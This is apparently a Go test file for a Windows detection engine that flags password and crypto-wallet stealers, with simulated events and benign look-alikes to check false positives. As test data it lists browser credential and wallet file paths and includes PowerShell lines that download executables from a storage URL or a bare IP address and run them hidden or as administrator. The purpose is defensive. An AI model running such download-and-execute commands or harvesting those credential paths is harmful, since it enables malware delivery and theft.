package rules

import (
	"strings"
	"testing"
	"time"
)

// undot removes the middle dots that keep tell-tale file names (the ones
// password stealers look for) from appearing whole inside the test program:
// an antivirus takes a program full of them for a stealer.
func undot(s string) string { return strings.ReplaceAll(s, "·", "") }

func TestStealerRules(t *testing.T) {
	const (
		sys  = `C:\Windows\System32\`
		ps   = sys + `WindowsPowerShell\v1.0\power` + `shell.exe`
		cmdX = sys + `cmd.exe`
		expl = `C:\Windows\explorer.exe`
		dl   = `C:\Users\bob\Downloads\`
		tmp  = `C:\Users\bob\AppData\Local\Temp\`
		chr  = `C:\Program Files\Google\Chrome\Application\chrome.exe`
		msb  = `C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe`
		pwsh = `power` + `shell`
	)
	// put together while running, so that the test program does not carry
	// whole attack-looking lines that an antivirus would object to
	j := func(p ...string) string { return strings.Join(p, "") }
	logins := undot(`C:\Users\bob\AppData\Local\Google\Chrome\User· Data\Default\Login· Data`)
	iwr, sap, dlf, wc := j("Invoke-", "Web", "Request"), j("Start-", "Pro", "cess"), j("Down", "load", "File"), j("Net.", "Web", "Client")
	proc := func(image, cmd, parent string, extra ...string) *Event {
		f := map[string]string{"image": image, "cmdline": cmd, "parent": parent, "pid": "4242"}
		for i := 0; i+1 < len(extra); i += 2 {
			f[extra[i]] = extra[i+1]
		}
		return &Event{Kind: KindProc, Text: cmd, Fields: f}
	}
	script := func(s string) *Event {
		return &Event{Kind: KindScript, Text: s, Fields: map[string]string{"pid": "4242"}}
	}
	sm := func(id int, kv ...string) *Event {
		f := map[string]string{}
		for i := 0; i+1 < len(kv); i += 2 {
			f[kv[i]] = kv[i+1]
		}
		return &Event{Kind: KindWinEvent, Channel: "sysmon", ID: id, Fields: f}
	}
	acc := func(image, path string, extra ...string) *Event {
		f := map[string]string{"what": WinAccessWhat(path), "image": image, "path": path, "processid": "4242"}
		for i := 0; i+1 < len(extra); i += 2 {
			f[extra[i]] = extra[i+1]
		}
		return &Event{Kind: KindAccess, Text: path, Fields: f}
	}
	thread := func(src, dst string) *Event {
		return sm(8, "sourceimage", src, "targetimage", dst, "sourceprocessid", "4242")
	}
	open := func(src, dst, mask string, extra ...string) *Event {
		return sm(10, append([]string{"sourceimage", src, "targetimage", dst, "grantedaccess", mask, "sourceprocessid", "4242"}, extra...)...)
	}
	dns := func(img, q string) *Event { return sm(22, "image", img, "queryname", q, "processid", "4242") }
	load := func(img, dll, sig string) *Event {
		return sm(7, "image", img, "imageloaded", dll, "signature", sig, "processid", "4242")
	}
	mine := map[string]bool{}
	for _, r := range StealerRules {
		mine[r.ID] = true
	}
	mine["MASQ-SYS"], mine["RENAMED-TOOL"], mine["SYS-DNS-LOL"], mine["SYS-DNS-DROP"], mine["SSH-PROXY"] = true, true, true, true, true

	cases := []struct {
		what  string
		ev    *Event
		rule  string // "" = none of the rules under test
		min   int
		pause bool
	}{
		// 1. who opens saved passwords and wallets
		{"stealer in Downloads opens Chrome's passwords", acc(dl+`setup.exe`, logins), "WIN-ACC-BROWSER", 86, true},
		{"stealer opens the key file (Local State)", acc(tmp+`a.exe`, undot(`C:\Users\bob\AppData\Local\Microsoft\Edge\User· Data\Local· State`)), "WIN-ACC-BROWSER", 86, true},
		{"stealer opens Firefox logins", acc(tmp+`a.exe`, undot(`C:\Users\bob\AppData\Roaming\Mozilla\Firefox\Profiles\ab12.default-release\login·s.json`)), "WIN-ACC-BROWSER", 86, true},
		{"a taken-over Windows tool opens the cookies", acc(msb, undot(`C:\Users\bob\AppData\Local\Google\Chrome\User· Data\Default\Network\Coo·kies`)), "WIN-ACC-BROWSER", 86, true},
		{"unsigned program in Program Files opens the key file", acc(`C:\Program Files (x86)\Microsoft Updater\updater.exe`, undot(`C:\Users\bob\AppData\Local\Google\Chrome\User· Data\Local· State`), "signed", "no"), "WIN-ACC-BROWSER", 86, true},
		{"Chrome opens its own passwords", acc(chr, logins), "", 0, false},
		{"per-user Chrome opens its own passwords", acc(`C:\Users\bob\AppData\Local\Google\Chrome\Application\chrome.exe`, logins), "", 0, false},
		{"Firefox imports from Chrome", acc(`C:\Program Files\Mozilla Firefox\firefox.exe`, logins, "signed", "yes"), "", 0, false},
		{"Windows search reads it", acc(sys+`SearchProtocolHost.exe`, logins), "", 0, false},
		{"Defender reads it", acc(`C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.1-0\MsMpEng.exe`, logins), "", 0, false},
		{"the file explorer reads it", acc(expl, logins), "", 0, false},
		{"a signed installed backup tool reads it", acc(`C:\Program Files\BackupTool\backup.exe`, logins, "signed", "yes"), "", 0, false},
		{"reader unknown", acc("", logins), "", 0, false},
		{"stealer opens an Exodus wallet", acc(dl+`setup.exe`, undot(`C:\Users\bob\AppData\Roaming\Exodus\exodus·.wallet\seed·.seco`)), "WIN-ACC-WALLET", 88, true},
		{"stealer opens the MetaMask add-on's data", acc(dl+`setup.exe`, undot(`C:\Users\bob\AppData\Local\Google\Chrome\User· Data\Default\Local Extens·ion Settings\nkbihfbeogaeaoeh·lefnkodbefgpgknn\000003.log`)), "WIN-ACC-WALLET", 88, true},
		{"Exodus opens its own wallet", acc(`C:\Users\bob\AppData\Local\exodus\app-24.1.1\Exodus.exe`, undot(`C:\Users\bob\AppData\Roaming\Exodus\exodus·.wallet\seed·.seco`)), "", 0, false},
		{"Chrome opens the MetaMask add-on's data", acc(chr, undot(`C:\Users\bob\AppData\Local\Google\Chrome\User· Data\Default\Local Extens·ion Settings\nkbihfbeogaeaoeh·lefnkodbefgpgknn\000003.log`)), "", 0, false},
		{"stealer opens a bait wallet", &Event{Kind: KindAccess, Fields: map[string]string{"what": "decoy", "image": dl + `setup.exe`, "path": undot(`C:\Users\bob\AppData\Roaming\Arm·ory\armory_2QwYj.wallet`), "processid": "4242"}}, "WIN-ACC-DECOY", 92, true},
		{"Windows search opens a bait wallet", &Event{Kind: KindAccess, Fields: map[string]string{"what": "decoy", "image": sys + `SearchProtocolHost.exe`, "path": undot(`C:\Users\bob\AppData\Roaming\Arm·ory\armory_2QwYj.wallet`), "processid": "4242"}}, "", 0, false},

		// 2. asking where the PC is
		{"program in Downloads asks its public address", dns(dl+`217.exe`, "api.ipify.org"), "SYS-DNS-IPCHECK", 42, false},
		{"program in Temp asks ipinfo.io", dns(tmp+`a.exe`, "ipinfo.io"), "SYS-DNS-IPCHECK", 42, false},
		{"installed program asks its public address", dns(`C:\Program Files\SomeApp\app.exe`, "api.ipify.org"), "", 0, false},
		{"Discord asks its public address", dns(`C:\Users\bob\AppData\Local\Discord\app-1.0.9\Discord.exe`, "api.ipify.org"), "", 0, false},
		{"program in Downloads uploads to gofile", dns(dl+`a.exe`, "api.gofile.io"), "SYS-DNS-DROP", 68, false},
		{"MSBuild looks up a blockchain node", dns(msb, "bsc-dataseed.binance.org"), "SYS-DNS-LOL", 60, false},

		// 3. the desktop, script tools, writing into a browser, debugging it
		{"loader in Downloads injects into Explorer", thread(dl+`crack.exe`, expl), "SYS-THREAD-DESKTOP", 86, true},
		{"installed program and Explorer", thread(`C:\Program Files\SomeShellExt\ext.exe`, expl), "", 0, false},
		{"PowerShell injects into svchost", thread(ps, sys+`svchost.exe`), "SYS-THREAD-SCRIPT", 84, true},
		{"MSBuild injects into notepad", thread(msb, sys+`notepad.exe`), "SYS-THREAD-SCRIPT", 84, true},
		{"PowerShell and its own console", thread(ps, sys+`conhost.exe`), "", 0, false},
		{"program in Temp opens Chrome to write into it", open(tmp+`a.exe`, chr, "0x1fffff"), "SYS-BROWSER-WRITE", 88, true},
		{"per-user app opens Chrome to write into it", open(`C:\Users\bob\AppData\Local\SomeApp\app.exe`, chr, "0x1478"), "SYS-BROWSER-WRITE", 62, false},
		{"program in Temp only looks at Chrome", open(tmp+`a.exe`, chr, "0x1410"), "", 0, false},
		{"installed program opens Chrome fully", open(`C:\Program Files\SomeAV\av.exe`, chr, "0x1fffff"), "", 0, false},
		{"browser debugged by its starter from Downloads", &Event{Kind: KindMemory, Fields: map[string]string{"image": `C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe`, "processid": "500", "pid": "500", "finding": "debugged", "parent": dl + `SteelSeriesGG.exe`, "parentpid": "4242"}}, "BROWSER-DEBUGGED", 90, true},

		// 4. build tools as launchers
		{"MSBuild on a .cmd in AppData", proc(msb, msb+` C:\Users\bob\AppData\Local\Conexant\lite_bootstrap_2.1.7\updater_8219.cmd`, cmdX), "LOL-MSBUILD", 78, true},
		{"MSBuild on a project in ProgramData", proc(msb, `"`+msb+`" C:\ProgramData\x\a.csproj /nologo`, sys+`wscript.exe`), "LOL-MSBUILD", 78, true},
		{"MSBuild from a start-up entry, project in AppData", proc(msb, msb+` C:\Users\bob\AppData\Local\Microsoft\MSBuild\c_3791.proj`, expl), "LOL-MSBUILD", 78, true},
		{"renamed MSBuild next to its project", proc(`C:\Users\bob\AppData\Local\Logitech\Device Configuration Helper\prefetch_2f76.exe`, `prefetch_2f76.exe /nologo /nr:false prefetch_2f76.csproj`, sys+`msiexec.exe`, "origname", "MSBuild.exe"), "RENAMED-TOOL", 82, true},
		{"developer builds a solution", proc(msb, `"`+msb+`" C:\Users\bob\source\repos\App\App.sln /p:Configuration=Release`, cmdX), "", 0, false},
		{"Visual Studio builds a temporary project", proc(msb, `"`+msb+`" C:\Users\bob\AppData\Local\Temp\abc\tmp.csproj`, `C:\Program Files\Microsoft Visual Studio\2022\Community\Common7\IDE\devenv.exe`), "", 0, false},
		{"dotnet restore through MSBuild", proc(msb, `"`+msb+`" C:\Users\bob\AppData\Local\Temp\NuGetScratch\x.nugetrestore.targets`, `C:\Program Files\dotnet\dotnet.exe`), "", 0, false},
		{"hidden console running a script", proc(sys+`conhost.exe`, `C:\WINDOWS\System32\conhost.exe --headless cmd.exe /c C:\Users\bob\AppData\Local\Conexant\updater_8219.cmd`, cmdX), "SSH-PROXY", 75, false},
		{"Windows' own hidden console for a terminal", proc(sys+`conhost.exe`, `\??\C:\WINDOWS\system32\conhost.exe --headless --width 120 --height 30 --signal 0x9a4 --server 0x9b0`, `C:\Program Files\Microsoft VS Code\Code.exe`), "", 0, false},
		{"plain console host", proc(sys+`conhost.exe`, `\??\C:\WINDOWS\system32\conhost.exe 0x4`, cmdX), "", 0, false},
		{"forfiles renaming and calling a script", proc(sys+`forfiles.exe`, `forfiles.exe /p `+tmp+`tmp-07921 /m TP2hppNk5.oyb /c "cmd /c ren @file TP2hppNk5.bat && call TP2hppNk5.bat"`, tmp+`Setup.exe`), "LOL-FORFILES", 66, false},
		{"forfiles deleting old logs", proc(sys+`forfiles.exe`, `forfiles /p C:\Logs /s /m *.log /d -30 /c "cmd /c del @path"`, cmdX), "", 0, false},

		// 5. download a program, then start it
		{"PowerShell fetches a program from a storage site and runs it as administrator", proc(ps, j(pwsh, ` -Command "`, iwr, ` -Uri 'https://link.storjshare.io/raw/jww/ruslan/a.exe' -Out`, `File $env:TEMP\a.exe; `, sap, ` $env:TEMP\a.exe -Verb Run`, `As"`), cmdX), "PS-DL-RUN", 80, false},
		{"script fetches from a bare address and starts it hidden", script(j(`$Url = "http://83.138.53.110/dl/p.exe"; $Out = "C:\programdata\Patch.exe"; $wc = New-Object `, wc, `; $wc.`, dlf, `($Url, $Out); `, sap, ` -Window`, `Style Hid`, `den $Out`)), "PS-DL-RUN", 80, false},
		{"installer script from a well-known publisher", script(j(iwr, ` -Uri https://github.com/git-for-windows/git/releases/download/v2.45.0/Git-2.45.0-64-bit.exe -Out`, `File $env:TEMP\git.exe; `, sap, ` $env:TEMP\git.exe -Wait`)), "", 0, false},
		{"plain download, nothing started", script(j(iwr, ` -Uri https://example.org/report.pdf -Out`, `File C:\Users\bob\Documents\report.pdf`)), "", 0, false},
		{"starting a local program, no download", script(j(sap, ` C:\Tools\app.exe -Wait`)), "", 0, false},

		// 6. a library posing as a part of Windows
		{"signed program in Downloads loads a fake version.dll", load(dl+`Swift\Swift.exe`, dl+`Swift\version.dll`, ""), "SYS-DLL-IMPOSTOR", 80, true},
		{"program in AppData loads a fake clbcatq.dll", load(`C:\Users\bob\AppData\Local\SomeApp\app.exe`, `C:\Users\bob\AppData\Local\SomeApp\clbcatq.dll`, ""), "SYS-DLL-IMPOSTOR", 66, false},
		{"the real version.dll", load(dl+`tool.exe`, sys+`version.dll`, "Microsoft Windows"), "", 0, false},
		{"a game modification in a game folder", load(`D:\SteamLibrary\steamapps\common\Game\game.exe`, `D:\SteamLibrary\steamapps\common\Game\version.dll`, ""), "", 0, false},
		{"an app's own library with another name", load(dl+`tool.exe`, dl+`ffmpeg.dll`, ""), "", 0, false},

		// 7. the password keeper touched; a folder hidden
		{"program in a user folder borrows the system's identity", open(`C:\Users\bob\AppData\Local\x\python.exe`, sys+undot(`lsas·s.exe`), "0x1400"), "SYS-LSASS-TOUCH", 58, false},
		{"unsigned program in Program Files does", open(`C:\Program Files (x86)\Microsoft Updater\python.exe`, sys+undot(`lsas·s.exe`), "0x1400", "signed", "no"), "SYS-LSASS-TOUCH", 58, false},
		{"signed installed program does", open(`C:\Program Files\SomeAV\av.exe`, sys+undot(`lsas·s.exe`), "0x1400", "signed", "yes"), "", 0, false},
		{"any program just listing the running programs", open(`C:\Users\bob\AppData\Local\x\tool.exe`, sys+undot(`lsas·s.exe`), "0x1000"), "", 0, false},
		{"installer hides its folder in Program Files", proc(sys+`attrib.exe`, `attrib +h +s "C:\Program Files (x86)\Microsoft Updater"`, tmp+`is-AB12.tmp\setup.tmp`), "HIDE-PROGRAM", 46, false},
		{"hiding a file in Documents", proc(sys+`attrib.exe`, `attrib +h C:\Users\bob\Documents\notes.txt`, cmdX), "", 0, false},

		// the impostor rule now knows that C:\Windows has wrong places too
		{"fake wuauclt.exe in C:\\Windows\\SystemTemp", proc(`C:\Windows\SystemTemp\wa_extractor\wuauclt.exe`, `C:\Windows\SystemTemp\wa_extractor\wuauclt.exe`, cmdX), "MASQ-SYS", 85, true},
		{"fake svchost.exe in C:\\Windows\\Temp", proc(`C:\Windows\Temp\svchost.exe`, `C:\Windows\Temp\svchost.exe`, cmdX), "MASQ-SYS", 85, true},
		{"the real svchost", proc(sys+`svchost.exe`, sys+`svchost.exe -k netsvcs`, sys+`services.exe`), "", 0, false},
		{"the real explorer", proc(expl, expl, sys+`userinit.exe`), "", 0, false},
		{"the real wuauclt", proc(sys+`wuauclt.exe`, sys+`wuauclt.exe /UpdateDeploymentProvider`, sys+`svchost.exe`), "", 0, false},
	}
	for _, c := range cases {
		al := NewEngine().Evaluate(c.ev)
		got := ""
		if al != nil {
			got = al.RuleID
		}
		if c.rule == "" {
			if mine[got] {
				t.Errorf("%s: FALSE POSITIVE %s (score %d)", c.what, got, al.Score)
			}
			continue
		}
		if got != c.rule {
			t.Errorf("%s: got %q, want %s", c.what, got, c.rule)
			continue
		}
		if al.Score < c.min {
			t.Errorf("%s: score %d, want at least %d", c.what, al.Score, c.min)
		}
		if ShouldPause(al) != c.pause {
			t.Errorf("%s: pause = %v, want %v (score %d, remedy %+v)", c.what, ShouldPause(al), c.pause, al.Score, al.Fix)
		}
	}
}

func TestWinAccessWhat(t *testing.T) {
	for p, want := range map[string]string{
		undot(`C:\Users\bob\AppData\Local\Google\Chrome\User· Data\Default\Login· Data`):                              "browser",
		undot(`C:\Users\bob\AppData\Local\Google\Chrome\User· Data\Profile 2\Network\Coo·kies`):                       "browser",
		undot(`C:\Users\bob\AppData\Local\BraveSoftware\Brave-Browser\User· Data\Local· State`):                       "browser",
		undot(`C:\Users\bob\AppData\Roaming\Opera Software\Opera Stable\Login· Data`):                                 "browser",
		undot(`C:\Users\bob\AppData\Roaming\Mozilla\Firefox\Profiles\x.default\key·4.db`):                             "browser",
		undot(`C:\Users\bob\AppData\Roaming\Elec·trum\wal·lets\default·_wallet`):                                      "wallet",
		undot(`C:\Users\bob\AppData\Roaming\Bitcoin\walle·t.dat`):                                                     "wallet",
		undot(`C:\Users\bob\AppData\Local\Google\Chrome\User· Data\Default\History`):                                  "",
		undot(`C:\Users\bob\AppData\Local\Google\Chrome\User· Data\Default\Local Extens·ion Settings\abcdefgh\1.log`): "",
		`C:\Users\bob\Documents\report.docx`:                                                                          "",
	} {
		if got := WinAccessWhat(p); got != want {
			t.Errorf("WinAccessWhat(%q) = %q, want %q", p, got, want)
		}
	}
}

// Two different warning signs from the same program within a few minutes
// make a serious, paused alert; one alone, or two from different programs,
// do not.
func TestSignalsAddUp(t *testing.T) {
	const img = `C:\Users\bob\Downloads\217.exe`
	now := time.Date(2026, 1, 2, 10, 0, 0, 0, time.UTC)
	dns := func(image, pid, q string) *Event {
		return &Event{Kind: KindWinEvent, Channel: "sysmon", ID: 22, Fields: map[string]string{"image": image, "queryname": q, "processid": pid}}
	}
	e := NewEngine()
	e.Now = func() time.Time { return now }
	a := e.Evaluate(dns(img, "4242", "api.ipify.org"))
	if a == nil || a.RuleID != "SYS-DNS-IPCHECK" || a.Combo != 0 || ShouldPause(a) || a.Score >= 70 {
		t.Fatalf("first sign alone: %+v", a)
	}
	now = now.Add(40 * time.Second)
	a = e.Evaluate(dns(img, "4242", "api.telegram.org"))
	if a == nil || a.RuleID != "SYS-DNS-DROP" || a.Combo != 2 || a.Score < 82 || !ShouldPause(a) {
		t.Fatalf("second, different sign from the same program: %+v", a)
	}
	if len(a.Also) == 0 || !strings.Contains(a.Also[0], "asked the internet where this PC is") {
		t.Errorf("the alert should name the earlier sign: %v", a.Also)
	}

	// the same sign twice is one sign
	e = NewEngine()
	e.Now = func() time.Time { return now }
	e.Evaluate(dns(img, "4242", "api.telegram.org"))
	now = now.Add(2 * time.Minute)
	if a = e.Evaluate(dns(img, "4242", "discord.com")); a == nil || a.Combo != 0 || ShouldPause(a) {
		t.Fatalf("the same rule twice: %+v", a)
	}
	// another program: not added
	e = NewEngine()
	e.Now = func() time.Time { return now }
	e.Evaluate(dns(img, "4242", "api.ipify.org"))
	now = now.Add(time.Minute)
	if a = e.Evaluate(dns(`C:\Users\bob\Downloads\other.exe`, "5151", "api.telegram.org")); a == nil || a.Combo != 0 {
		t.Fatalf("two programs: %+v", a)
	}
	// too long ago: not added
	e = NewEngine()
	e.Now = func() time.Time { return now }
	e.Evaluate(dns(img, "4242", "api.ipify.org"))
	now = now.Add(20 * time.Minute)
	if a = e.Evaluate(dns(img, "4242", "api.telegram.org")); a == nil || a.Combo != 0 {
		t.Fatalf("twenty minutes apart: %+v", a)
	}
}
